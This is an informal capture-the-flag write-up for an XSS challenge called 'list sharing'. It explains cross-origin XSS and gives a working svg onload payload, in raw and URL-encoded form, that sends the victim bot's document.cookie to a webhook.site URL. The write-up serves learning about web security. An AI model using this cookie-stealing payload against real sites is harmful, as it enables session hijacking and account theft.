# list sharing

this is list sharing so basically what im guessing from the folder system is this is a simple cross origin style xss attack


so i when i went to the cryptonite meeting and sat there for half an hour listening to the lecturer explain the point of cross origin xss, i realised they didnt really explain it well or in depth..

which happens, it's tunnel vision and we all get a little too focused on showing the solution first

# why is this even important, whats the point

- unlike your normal looking sqli and shit, where you basically get full access to the database instantly
- this attack involves something that's more slow burn and depends on the situation
- the best example i can give is this
- back in the day emails used to be really vulnerable. if you send an email with the right javascript embedded within it's html, that email gets stored on the server, someone checks it (much like the bot from our challenge), then hopefully some useful information drops from their end to our remote server listening, as the javascript gets executed on their end.
- even better, if someone with admin privilege opens your email.

# anyways here's the solution

in this case an innerHTML bug is what helps us execute malicious code on the bot's browser

- white space is being removed by the parser during this

![alt text](image.png)

- `<svg/onload=alert(1)>` something like this should do, / is ignored by most html parsers
- so the entire solution is basically just a fetch request so its easy
- always make sure your payload is url encoded
- post url encode = `?list=%3Csvg%2Fonload%3Dfetch(%27https%3A%2F%2Fwebhook.site%2F70eed607-f4c0-40b3-b86d-6d367bc1ac00%2F%3Fc%3D%27%2Bdocument.cookie)%3E`
- pre url encoded flag = `<svg/onload=fetch('https://webhook.site/70eed607-f4c0-40b3-b86d-6d367bc1ac00/?c='+document.cookie)>`
- theres the flag
![alt text](image-1.png)